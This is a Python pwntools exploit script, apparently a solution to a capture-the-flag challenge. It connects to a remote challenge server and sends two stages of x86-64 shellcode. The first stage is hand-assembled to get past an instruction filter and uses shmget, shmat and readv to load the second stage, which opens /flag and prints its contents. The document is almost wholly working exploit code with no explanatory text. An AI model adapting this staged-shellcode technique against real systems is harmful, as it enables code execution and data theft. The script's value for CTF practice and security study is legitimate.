#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.os = 'linux'
context.log_level = 'debug'

# p = process("./childcode")
# p = gdb.debug("./childcode")
p = remote("pwn-eacf32a599.challenge.xctf.org.cn", 9999, ssl=True)

usable_shellcode = """
        push rax
        push rbp
        pop rdi
        pop rdx
        
        inc ebx
        dec eax
        dec ebp

        .byte 0x05, 0x05, 0x00, 0x00, 0x00      # add eax, strict dword 5
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00   # imul edx, edx, strict dword 0

        .byte 0x32, 0xd7    # xor dl, bh
        .byte 0x32, 0xf0    # xor dh, al
        .byte 0x32,0xe6     # xor ah, dh      
 
        .byte 0x87, 0xC3    # xchg ebx, eax 
        xchg edi, edx
        xchg esi, esp
        xchg esi, eax
        xchg eax, ecx
                
        mov esi, 5
        mov ecx, 5

        syscall
                
        jmp rsi
"""

shellcode_1 = asm("""
        // clean the registers
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x87, 0xC3    # xchg ebx, eax
        xchg esi, eax
        mov esi, 0
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        xchg edi, edx
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        mov ecx, 0
                  
        // shmget(key=0, size=0x500, shmflg=0x3ff)
        mov esi, 0x500
        .byte 0x05, 0x00, 0xff, 0x00, 0x00      # add eax, strict dword 0xff00 
        .byte 0x87, 0xC3    # xchg ebx, eax 
        .byte 0x32, 0xd7    # xor dl, bh
        .byte 0x05, 0x05, 0x00, 0x00, 0x00      # add eax, strict dword 0x05
        dec eax
        dec eax
        .byte 0x32, 0xf0    # xor dh, al
        .byte 0x05, 0x1e, 0x00, 0x00, 0x00      # add eax, strict dword 0x1e
        dec eax
        dec eax
        dec eax
        dec eax
        syscall
                  
        // shmat(shmid=ret, shmaddr=0x50000, shmflg=0x8000)
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        .byte 0x32, 0xf0    # xor dh, al        
        .byte 0x32,0xe6     # xor ah, dh
        .byte 0x87, 0xC3    # xchg ebx, eax 
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        .byte 0x32, 0xd7    # xor dl, bh
        xchg edi, edx
        mov esi, 0
        xchg esi, eax 
        .byte 0x05, 0x82, 0x00, 0x00, 0x00      # add eax, strict dword 0x82
        dec eax
        dec eax
        .byte 0x32, 0xf0    # xor dh, al
        mov esi, 0
        xchg esi, eax 
        .byte 0x05, 0x1e, 0x00, 0x00, 0x00      # add eax, strict dword 0x1e
        mov esi, 0x50000
        syscall
        
        // readv(fd=0, iovec={iov_base=shmaddr, iov_len=0x500), iovcnt=1)
        mov esi, 0x50000
        xchg esi, esp
        pop rdx
        pop rdx
        mov esi, 0x500
        xchg esi, eax
        push rax  
        mov esi, 0x50000
        xchg esi, eax
        push rax 
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        xchg edi, edx  
        .byte 0x69, 0xD2, 0x00, 0x00, 0x00, 0x00    # imul edx, edx, strict dword 0
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x05, 0xff, 0x00, 0x00, 0x00      # add eax, strict dword 0xff
        .byte 0x87, 0xC3    # xchg ebx, eax 
        inc ebx
        .byte 0x32, 0xd7    # xor dl, bh
        mov esi, 0
        xchg esi, eax 
        mov esi, 0
        .byte 0x05, 0x14, 0x00, 0x00, 0x00      # add eax, strict dword 0x14
        dec eax
        mov esi, 0x50000
        syscall 
        mov esi, 0x50000
        jmp rsi
""")

p.sendlineafter(b"codelen: ", str(len(shellcode_1)).encode())
p.sendafter(b"code: ", shellcode_1)

shellcode_2 = asm("""
        // openat(dirfd, pathname="/flag", flags=0, mode=0)
        mov rax, 0x101
        mov rdi, 0
        lea rsi, [rip + flag]   
        mov rdx, 0
        mov r10, 0
        syscall
        
        // readv(fd=ret, iovec={iov_base=stack, iov_len=0x50}, iovcnt=1)
        mov rdi, rax
        pop rax
        pop rax
        push 0x100
        lea rsi, [rip + flag] 
        push rsi
        mov rsi, rsp
        mov rdx, 1
        mov rax, 0x13
        syscall

        // writev(fd=1, iovec={iov_base=stack, iov_len=0x50}, iovcnt=1)
        mov rdi, 1
        pop rax
        pop rax
        push 0x100
        lea rsi, [rip + flag] 
        push rsi
        mov rsi, rsp
        mov rdx, 1
        mov rax, 0x14
        syscall

        flag:
        .string "/flag"     
""")

p.send(shellcode_2)

p.interactive()